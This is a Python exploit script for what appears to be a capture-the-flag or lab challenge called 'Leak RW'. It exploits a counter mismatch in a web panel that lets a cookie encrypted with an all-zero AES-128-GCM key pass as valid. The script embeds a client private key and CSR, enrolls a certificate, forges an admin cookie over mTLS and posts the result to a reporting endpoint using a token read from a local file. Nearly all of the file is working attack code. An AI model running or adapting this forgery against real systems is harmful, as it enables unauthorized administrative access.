#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Leak RW challenge exploit.

Core bug: panel uses two different counters for session-key storage and lookup.
  store: sess_keys[sid_ctr & 0xfff]         sid_ctr starts at 1
  load : sess_keys[(conn_count-1)&0xfff]    conn_count starts at 0
On a pristine panel the first mTLS session writes slot 1 while the lookup reads
slot 0, which was never written and is still zero (.bss).  Therefore a cookie
encrypted with an all-zero AES-128-GCM key is accepted by /login; put
"role=admin" in the plaintext and the panel answers [+] FORGED LOGIN ACCEPTED.

Requires: stdlib only (pure-python AES-128-GCM), no openssl needed at runtime.
The embedded client key+CSR is submitted to /enroll to obtain a CA-signed cert.
"""

import argparse
import binascii
import json
import os
import secrets
import socket
import ssl
import sys
import tempfile
import time
import urllib.request

# bypass any system/HTTP proxy for target LAN requests
_OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))

# ---------------------------------------------------------------------------
# Embedded client credentials for POST /enroll (CSR only; key never leaves exp)
# ---------------------------------------------------------------------------
EMBEDDED_KEY = """-----BEGIN PRIVATE KEY-----
MIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQCjUOeX9KGQyGHB
h15sKuQyRgFQKEIHSAOH2LY8aBudElNMbnfiyaA3kjpY+5J1Lb0GMZgS0MiXtfUj
CB+3qJC2RSpFZRsVymRuvXN0w1QiB5B6CHeqLHfAb7g32bTKBViaGogVV4hcfWJc
Oi8/F2YALx39eZha5XnHFxoTKsfiTIVCDQpvxyWqZ6xMs2cMYzTpW2lxXKECrMMG
0moW8n/gkBMohuJb56Tj8ECInoUIW5T5XeI0IvX+EeizgPIuoYuGU46cofHox2Wz
kLGkI6zAFpx9c83NWMi+bRFBhp7j8tfynNUB6HmooE5VIMN/GOtNRawKS7PhnWIg
kZbeSdq3AgMBAAECggEAQPlrokt7yefG6KFsIfmwfwXV+OeDWXU/nljMK905ezSy
ujpK7QnNeb5uAz/XRVJUnTW27GlvHNiR9gWB5OYl6LY8uo4eh/1VFq+90urxOnaq
9roOrb/yRrfL4UB2ilc1KF483MzN3gouS0YEzQOIm7MjKdiqEiOw3tHkmFKRYoju
mcXAuOyt1Y6wH/NuZolElH9NtU0kBpTX6DbVcUL+B4/PUiMdK3m7DPCedPFeH07X
1XFL/7jos+i4A/5EpS5q8YxDXeBAsRLAY7Fc4pHLCY+PtWloxIP0+7JdGNv6ra0L
jfFcVYatpsrHbAoA2s75V6AA70F54FgCxml+H2Ol6QKBgQDhHJTRafmxQQ+BddAC
nR9tT0WxZflxf7FMK5mC+5HYdQ9WEx4iYA2P2g1/jUnQiZFeF1kX0jhD+mF7PRY2
jiZsg8MObVT0uy1AOZ4GZXAaLrqRlq8t7xWr629HTE35D/IVdzRExAeGwq8vxZGi
69mYuAPqAN20KaBtSb3Jfd2fPwKBgQC5uaZ7b/6RmCiG1N65olQfC/5/E71OMmYp
MniaXYtcdLgSQ39USO/l/flwtLf7r87/3NkZaRwSpNqh+WQ92UohieEsp0QCZzoU
Ifj8fipz4H6vJNQ5Ym9rCntGY6Df5cRk2BhPX2dMEHTKtCDh5XkkQ4ZuocSWB8OB
/n73TqneiQKBgB3kzMJuf1ERobyAZ6ohMW4zq76eGxz+Zw4FcDJbtAd5rBqzGTpZ
ZROoUkiQ+69sxVgoY5VtPjmQw2c5OnzuLZ4VdU6yKCkDvkOcIycYS2W+tNnml8bS
zB7zeeiO8n/TpUNCfDdxjMpRijAe3XM0PMYyEZr+mHJ3YK2CsGhUhZzDAoGAKOPr
+I9ez/VdLtpdMye/N5qvbJEPA9Fq1rUrAmmIDlIQWM0NkqQAVXXGXn8bZsl9XK3m
CocuzBgJntHGtStK+/lcXzVwbssFaXtVU1n/xMVvfuYv53Z5q2qCW6wBtmnjBITj
TU5m8sNIw3xHJRUdx9MqHN925cVN0SgUEiT6l2kCgYEAjiYz1XDRKxbJmJE5A2Oi
1x7GxFGszOzDvEb7ljSvMg9TX6by3Iq++l6LGOKaa869c0fKq4ShW32lJbtLTFkI
KK7LAUSnseJ+xiCjxqqIvLEAkvBaz7ElHIGyd5vg/lqf1HJi/wMOARIPfEV5J0tn
Y7CYrDBGkehp8A5I8oxhOzU=
-----END PRIVATE KEY-----"""

EMBEDDED_CSR = """-----BEGIN CERTIFICATE REQUEST-----
MIICWDCCAUACAQAwEzERMA8GA1UEAwwIbGVhay1leHAwggEiMA0GCSqGSIb3DQEB
AQUAA4IBDwAwggEKAoIBAQCjUOeX9KGQyGHBh15sKuQyRgFQKEIHSAOH2LY8aBud
ElNMbnfiyaA3kjpY+5J1Lb0GMZgS0MiXtfUjCB+3qJC2RSpFZRsVymRuvXN0w1Qi
B5B6CHeqLHfAb7g32bTKBViaGogVV4hcfWJcOi8/F2YALx39eZha5XnHFxoTKsfi
TIVCDQpvxyWqZ6xMs2cMYzTpW2lxXKECrMMG0moW8n/gkBMohuJb56Tj8ECInoUI
W5T5XeI0IvX+EeizgPIuoYuGU46cofHox2WzkLGkI6zAFpx9c83NWMi+bRFBhp7j
8tfynNUB6HmooE5VIMN/GOtNRawKS7PhnWIgkZbeSdq3AgMBAAGgADANBgkqhkiG
9w0BAQsFAAOCAQEASFYfzP2aw5jwq0mVs9FgFqPaXON+o5c798OpJzMnGnOUcQ11
QXwjoTFhlUdIsQBT5ET3OjA8qRsKDKGNO+TEL4HMoZcVdJEH9wNSGKtPzJe81R7Y
SS/RKEZJYkU4T9WI2nAgFXYegS5xqWpmfWywswKng8tQDBElbak97YgZ3k+g1T/p
2N+1vmHqQPf1ecfEPE4YycDiC/AaAyBNGduWzLVZCDyqEPIIfSCzOUNnqw/Tb/W2
Zi+Vs+7mLQWreD4auPZfu+stWSC7wHzTWlNx4g4GT5+DfGeHqa+WcdWMB+UbhNVB
uRre7E4f8+Nz9qThZbNcxblnxPlTb8LBEPsF1Q==
-----END CERTIFICATE REQUEST-----"""


# ---------------------------------------------------------------------------
# Minimal AES-128 (encrypt only) + GCM (encrypt only), pure python
# ---------------------------------------------------------------------------
SBOX = [
    0x63, 0x7c, 0x77, 0x7b, 0xf2, 0x6b, 0x6f, 0xc5, 0x30, 0x01, 0x67, 0x2b, 0xfe, 0xd7, 0xab, 0x76,
    0xca, 0x82, 0xc9, 0x7d, 0xfa, 0x59, 0x47, 0xf0, 0xad, 0xd4, 0xa2, 0xaf, 0x9c, 0xa4, 0x72, 0xc0,
    0xb7, 0xfd, 0x93, 0x26, 0x36, 0x3f, 0xf7, 0xcc, 0x34, 0xa5, 0xe5, 0xf1, 0x71, 0xd8, 0x31, 0x15,
    0x04, 0xc7, 0x23, 0xc3, 0x18, 0x96, 0x05, 0x9a, 0x07, 0x12, 0x80, 0xe2, 0xeb, 0x27, 0xb2, 0x75,
    0x09, 0x83, 0x2c, 0x1a, 0x1b, 0x6e, 0x5a, 0xa0, 0x52, 0x3b, 0xd6, 0xb3, 0x29, 0xe3, 0x2f, 0x84,
    0x53, 0xd1, 0x00, 0xed, 0x20, 0xfc, 0xb1, 0x5b, 0x6a, 0xcb, 0xbe, 0x39, 0x4a, 0x4c, 0x58, 0xcf,
    0xd0, 0xef, 0xaa, 0xfb, 0x43, 0x4d, 0x33, 0x85, 0x45, 0xf9, 0x02, 0x7f, 0x50, 0x3c, 0x9f, 0xa8,
    0x51, 0xa3, 0x40, 0x8f, 0x92, 0x9d, 0x38, 0xf5, 0xbc, 0xb6, 0xda, 0x21, 0x10, 0xff, 0xf3, 0xd2,
    0xcd, 0x0c, 0x13, 0xec, 0x5f, 0x97, 0x44, 0x17, 0xc4, 0xa7, 0x7e, 0x3d, 0x64, 0x5d, 0x19, 0x73,
    0x60, 0x81, 0x4f, 0xdc, 0x22, 0x2a, 0x90, 0x88, 0x46, 0xee, 0xb8, 0x14, 0xde, 0x5e, 0x0b, 0xdb,
    0xe0, 0x32, 0x3a, 0x0a, 0x49, 0x06, 0x24, 0x5c, 0xc2, 0xd3, 0xac, 0x62, 0x91, 0x95, 0xe4, 0x79,
    0xe7, 0xc8, 0x37, 0x6d, 0x8d, 0xd5, 0x4e, 0xa9, 0x6c, 0x56, 0xf4, 0xea, 0x65, 0x7a, 0xae, 0x08,
    0xba, 0x78, 0x25, 0x2e, 0x1c, 0xa6, 0xb4, 0xc6, 0xe8, 0xdd, 0x74, 0x1f, 0x4b, 0xbd, 0x8b, 0x8a,
    0x70, 0x3e, 0xb5, 0x66, 0x48, 0x03, 0xf6, 0x0e, 0x61, 0x35, 0x57, 0xb9, 0x86, 0xc1, 0x1d, 0x9e,
    0xe1, 0xf8, 0x98, 0x11, 0x69, 0xd9, 0x8e, 0x94, 0x9b, 0x1e, 0x87, 0xe9, 0xce, 0x55, 0x28, 0xdf,
    0x8c, 0xa1, 0x89, 0x0d, 0xbf, 0xe6, 0x42, 0x68, 0x41, 0x99, 0x2d, 0x0f, 0xb0, 0x54, 0xbb, 0x16,
]
RCON = [0x01, 0x02, 0x04, 0x08, 0x10, 0x20, 0x40, 0x80, 0x1B, 0x36]


def _xtime(a):
    a <<= 1
    if a & 0x100:
        a ^= 0x11B
    return a & 0xFF


def _expand_key(key):
    assert len(key) == 16
    w = [list(key[i:i + 4]) for i in range(0, 16, 4)]
    for i in range(4, 44):
        t = list(w[i - 1])
        if i % 4 == 0:
            t = t[1:] + t[:1]
            t = [SBOX[b] for b in t]
            t[0] ^= RCON[i // 4 - 1]
        w.append([w[i - 4][j] ^ t[j] for j in range(4)])
    return [sum(w[r * 4:r * 4 + 4], []) for r in range(11)]


def _encrypt_block(rk, block):
    s = list(block)
    s = [s[i] ^ rk[0][i] for i in range(16)]
    for rnd in range(1, 11):
        s = [SBOX[b] for b in s]
        t = [0] * 16
        for c in range(4):
            for r in range(4):
                t[r + 4 * c] = s[r + 4 * ((c + r) % 4)]
        s = t
        if rnd != 10:
            out = [0] * 16
            for c in range(4):
                a = s[4 * c:4 * c + 4]
                out[4 * c + 0] = _xtime(a[0]) ^ (_xtime(a[1]) ^ a[1]) ^ a[2] ^ a[3]
                out[4 * c + 1] = a[0] ^ _xtime(a[1]) ^ (_xtime(a[2]) ^ a[2]) ^ a[3]
                out[4 * c + 2] = a[0] ^ a[1] ^ _xtime(a[2]) ^ (_xtime(a[3]) ^ a[3])
                out[4 * c + 3] = (_xtime(a[0]) ^ a[0]) ^ a[1] ^ a[2] ^ _xtime(a[3])
            s = out
        s = [s[i] ^ rk[rnd][i] for i in range(16)]
    return bytes(s)


def _gf_mul(x, y):
    z = 0
    v = y
    for i in range(128):
        if x & (1 << (127 - i)):
            z ^= v
        if v & 1:
            v = (v >> 1) ^ (0xE1 << 120)
        else:
            v >>= 1
    return z


def _ghash(h, data):
    y = 0
    for i in range(0, len(data), 16):
        blk = data[i:i + 16].ljust(16, b"\x00")
        y = _gf_mul(y ^ int.from_bytes(blk, "big"), h)
    return y


def _pad16(b):
    return b + b"\x00" * ((16 - len(b) % 16) % 16)


def aes128gcm_encrypt(key, iv, plaintext, aad=b""):
    rk = _expand_key(key)
    h = int.from_bytes(_encrypt_block(rk, b"\x00" * 16), "big")
    j0 = iv + b"\x00\x00\x00\x01"
    stream = bytearray()
    ctr = 2  # first ciphertext block uses inc32(J0), J0 has counter 1
    while len(stream) < len(plaintext):
        blk = j0[:12] + (ctr & 0xFFFFFFFF).to_bytes(4, "big")
        stream += _encrypt_block(rk, blk)
        ctr += 1
    ct = bytes(a ^ b for a, b in zip(plaintext, stream))
    lens = (len(aad) * 8).to_bytes(8, "big") + (len(ct) * 8).to_bytes(8, "big")
    s = _ghash(h, _pad16(aad) + _pad16(ct) + lens)
    tag = (s ^ int.from_bytes(_encrypt_block(rk, j0), "big")).to_bytes(16, "big")
    return ct, tag


def build_cookie(key, plaintext, aad=b"panel", iv=None):
    iv = iv or secrets.token_bytes(12)
    ct, tag = aes128gcm_encrypt(key, iv, plaintext, aad)
    return (iv + ct + tag).hex()


# ---------------------------------------------------------------------------
# Network helpers
# ---------------------------------------------------------------------------
def enroll(host, port, csr_pem, timeout=20):
    body = binascii.hexlify(csr_pem).decode()
    req = urllib.request.Request(
        "http://%s:%d/enroll" % (host, port),
        data=body.encode(),
        headers={"Content-Type": "text/plain"},
    )
    with _OPENER.open(req, timeout=timeout) as resp:
        data = resp.read()
    if b"BEGIN CERTIFICATE" not in data:
        raise RuntimeError("enroll did not return a certificate: %r" % data[:200])
    return data.decode()


def tls_get(host, port, certfile, keyfile, req_bytes, timeout=15):
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    ctx.load_cert_chain(certfile, keyfile)
    with socket.create_connection((host, port), timeout=timeout) as sock:
        with ctx.wrap_socket(sock, server_hostname="panel") as ss:
            ss.sendall(req_bytes)
            data = b""
            while True:
                try:
                    chunk = ss.recv(65536)
                except (ssl.SSLError, OSError):
                    break
                if not chunk:
                    break
                data += chunk
    return data.decode("utf-8", "replace")


def login_request(cookie_hex):
    return (
        "GET /login HTTP/1.1\r\n"
        "Host: panel\r\n"
        "Cookie: sid=%s\r\n"
        "Connection: close\r\n\r\n" % cookie_hex
    ).encode()


def report(display_host, port, token, payload):
    req = urllib.request.Request(
        "http://%s:%d/report" % (display_host, port),
        data=json.dumps(payload).encode(),
        headers={"Content-Type": "application/json", "X-Report-Token": token},
    )
    try:
        with _OPENER.open(req, timeout=10) as resp:
            return resp.read().decode("utf-8", "replace")
    except Exception as exc:
        return "report failed: %r" % (exc,)


# ---------------------------------------------------------------------------
def main():
    ap = argparse.ArgumentParser(description="Leak panel zero-slot admin forgery")
    ap.add_argument("--host", default=None, help="target IP/host (default: 127.0.0.1 if local token found)")
    ap.add_argument("--enroll-port", type=int, default=9080)
    ap.add_argument("--app-port", type=int, default=9443)
    ap.add_argument("--display-port", type=int, default=8080)
    ap.add_argument("--token", default=None, help="display report token (X-Report-Token)")
    ap.add_argument("--token-file", default="/tmp/.display_token")
    ap.add_argument("--sid", default="00000000", help="8 hex chars to embed in the forged token")
    ap.add_argument("--no-report", action="store_true")
    ap.add_argument("--report-only", metavar="FILE", default=None,
                    help="re-post a saved result JSON (from a previous run) and exit")
    ap.add_argument("--insecure", action="store_true", help="do not abort when app port is not pristine")
    args = ap.parse_args()

    local_token = None
    try:
        with open(args.token_file, "r") as f:
            local_token = f.read().strip()
    except Exception:
        local_token = None

    host = args.host
    if host is None:
        host = "127.0.0.1" if local_token else None
    if host is None:
        print("[!] target host not given and %s not readable; use --host" % args.token_file)
        return 2

    if args.report_only:
        try:
            with open(args.report_only, "r", encoding="utf-8") as f:
                payload = json.load(f)
        except Exception as exc:
            print("[!] cannot read result file %s: %r" % (args.report_only, exc))
            return 2
        token = args.token or local_token
        if not token:
            print("[!] no display token: pass --token <current /tmp/.display_token>")
            return 2
        out = report(host, args.display_port, token, payload)
        print("[*] display report -> %s" % out)
        ok = '"ok":1' in out.replace(" ", "")
        if not ok:
            print("[!] token rejected; ask the operator for the CURRENT /tmp/.display_token")
        return 0 if ok else 5

    t0 = time.time()
    tmp = tempfile.mkdtemp(prefix="leakexp-")
    keyfile = os.path.join(tmp, "client.key")
    certfile = os.path.join(tmp, "client.pem")
    with open(keyfile, "w") as f:
        f.write(EMBEDDED_KEY)
    os.chmod(keyfile, 0o600)

    print("[*] target panel %s (enroll %d, app %d)" % (host, args.enroll_port, args.app_port))
    print("[*] enrolling client certificate ...")
    try:
        cert = enroll(host, args.enroll_port, EMBEDDED_CSR.encode())
    except Exception as exc:
        print("[!] enroll failed: %r" % (exc,))
        return 3
    with open(certfile, "w") as f:
        f.write(cert)
    print("[+] certificate issued (%d bytes)" % len(cert))

    # The one and only app-port connection before the forge: must be the first
    # mTLS session on a pristine panel.
    plaintext = ("token=panel-%s;role=admin" % args.sid).encode()
    cookie = build_cookie(b"\x00" * 16, plaintext)
    print("[*] forged admin cookie: %s... (%d bytes)" % (cookie[:40], len(cookie) // 2))
    print("[*] sending first mTLS request to /login ...")
    try:
        resp = tls_get(host, args.app_port, certfile, keyfile, login_request(cookie))
    except Exception as exc:
        print("[!] TLS request failed: %r" % (exc,))
        return 4

    forged = "FORGED LOGIN ACCEPTED" in resp
    body = resp.split("\r\n\r\n", 1)[-1].strip() if "\r\n\r\n" in resp else resp.strip()
    print("[*] panel response:\n%s" % body)

    control = ""
    if forged:
        print("[*] control: same plaintext under a random key (must be rejected)")
        bad = build_cookie(secrets.token_bytes(16), plaintext)
        try:
            cresp = tls_get(host, args.app_port, certfile, keyfile, login_request(bad))
            control = cresp.split("\r\n\r\n", 1)[-1].strip() if "\r\n\r\n" in cresp else cresp.strip()
            print("[*] control response: %s" % control)
        except Exception as exc:
            control = "control error: %r" % (exc,)
            print("[!] control request failed: %r" % (exc,))

    elapsed = int((time.time() - t0) * 1000)
    print("[%s] forged=%s elapsed=%dms" % ("+" if forged else "!", forged, elapsed))

    payload = {
        "stage": "done" if forged else "failed",
        "round": 1,
        "total_rounds": 5,
        "votes": [[0, 0]] * 16,
        "recovered": "zero-slot" if forged else "",
        "token": plaintext.decode(),
        "login": body,
        "control": control,
        "forged": bool(forged),
        "elapsed_ms": elapsed,
        "error": "" if forged else body[:200],
        "_keyhex": "00000000000000000000000000000000" if forged else "",
    }
    payload_json = json.dumps(payload)
    print("[*] result json: %s" % payload_json)

    if not args.no_report:
        token = args.token or local_token
        if not token:
            print("[!] no display token: pass --token or run on the target VM where")
            print("    /tmp/.display_token is readable (mode 600, same user).")
        else:
            out = report(host, args.display_port, token, payload)
            print("[*] display report -> %s" % out)
            if '"ok":1' not in out.replace(" ", ""):
                saved = os.path.join(os.getcwd(), "leak_result.json")
                try:
                    with open(saved, "w", encoding="utf-8") as f:
                        f.write(payload_json)
                    print("[!] result saved to %s" % saved)
                except Exception as exc:
                    saved = None
                    print("[!] could not save result: %r" % (exc,))
                print("[!] report not accepted (stale token / display unreachable).")
                print("    Ask the operator for the CURRENT /tmp/.display_token (it changes")
                print("    after every run-all.sh), then re-post the SAME result WITHOUT")
                print("    re-running the attack:")
                if saved:
                    print("    python exp_leak.py --report-only \"%s\" --host %s --token <NEW_TOKEN>" % (saved, host))
                print("    (cmd.exe equivalent:)")
                print("    curl.exe -s -X POST http://%s:%d/report -H \"X-Report-Token: <NEW_TOKEN>\" -H \"Content-Type: application/json\" --data-binary @leak_result.json" % (host, args.display_port))

    if not forged:
        print("[!] the zero slot was already consumed: another mTLS session reached the")
        print("    panel first.  Ask for an environment reset (stop-all.sh + run-all.sh)")
        print("    and retry; do not touch port %d before this script does." % args.app_port)
        return 1
    return 0


if __name__ == "__main__":
    sys.exit(main())
